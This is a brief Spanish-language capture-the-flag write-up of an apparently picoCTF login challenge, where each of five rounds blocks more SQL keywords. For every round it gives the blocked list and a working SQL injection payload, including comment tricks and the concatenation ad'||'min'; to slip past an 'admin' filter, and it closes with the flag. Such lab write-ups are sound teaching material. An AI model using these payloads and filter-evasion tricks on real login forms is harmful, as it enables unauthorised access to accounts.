
Bueno nos presentan un login en el que tenemos que ir bypasseando varios rounds. Nos dicen que esta filtrado.

Para el primer round esta filtrado
```
or
```
Porbamos hacer 
```
admin' -- -
```
y funciona.

El segundo round esta bloqueado 
```
"or", "and", "like", "=", "--"
```

probamos 
```
admin';
o
admin' /*
```
y funciona

El tercer round esta bloqueado
```
" ", "or", "and", "=", "like", ">", "<", "--"
```
probamos
```
admin';
```
y funciona

el cuarto round esta bloqueado
```
" ", "or", "and", "=", "like", ">", "<", "--", "admin"
```
probamos
```
ad'||'min';
```
y funciona.

el quinto round esta bloqueado
```
" ", "or", "and", "=", "like", ">", "<", "--", "union", "admin"
```
nuevamente usamos
```
ad'||'min';
```

y obtenemos la flag en el path /filter.php
```
picoCTF{y0u_m4d3_1t_79a0ddc6}
```